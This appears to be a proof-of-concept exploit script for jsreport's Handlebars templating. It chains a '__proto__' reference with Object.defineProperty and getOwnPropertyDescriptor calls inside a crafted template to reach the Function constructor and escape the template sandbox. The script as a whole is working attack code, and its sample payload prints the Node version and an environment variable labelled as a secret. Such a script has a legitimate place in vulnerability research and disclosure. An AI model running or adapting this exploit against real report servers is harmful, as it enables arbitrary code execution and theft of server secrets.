const resolveReferences = require('./vendor-jsreport/resolveReferences.js');
const engineFactory = require('./vendor-jsreport/handlebarsEngine.js');

const CODE = 'return "PWNED:" + process.version + ":" + (process.env.PROBE_SECRET_ENV || "noenv")';
function mkdata(){
  return resolveReferences(JSON.parse(JSON.stringify({
    $id:'1',
    name:{ $ref:'__proto__' },      // -> Object.prototype
    arr:[1],                         // -> to reach Array.prototype
    dCode:{ value: CODE },           // descriptor for Object.prototype[0]
    dLen:{ value: 1 },               // descriptor for Object.prototype.length
  })));
}
const O   = 'name.constructor';                       // Object
const GPO = `${O}.getPrototypeOf`;                    // Object.getPrototypeOf
const GOPD= `${O}.getOwnPropertyDescriptor`;          // Object.getOwnPropertyDescriptor
const DP  = `${O}.defineProperty`;                    // Object.defineProperty

const tpl = [
  `{{${DP} name "0" dCode}}`,
  `{{${DP} name "length" dLen}}`,
  `{{${DP} name "toString" (${GOPD} (${GPO} arr) "join")}}`,
  `{{#with (${GOPD} (${GPO} ${O}) "constructor") as |fd|}}`,
  `{{#with (fd.value "x")}}[[[{{this}}]]]{{/with}}`,
  `{{/with}}`
].join('');

console.log('TEMPLATE:\n' + tpl + '\n');
process.env.PROBE_SECRET_ENV = 'env-value-here';
try {
  const out = engineFactory(tpl, {})({}, mkdata());
  console.log('OUTPUT: ' + JSON.stringify(String(out)));
} catch (e) {
  console.log('ERROR: ' + e.message.split('\n').slice(0,3).join(' | '));
}
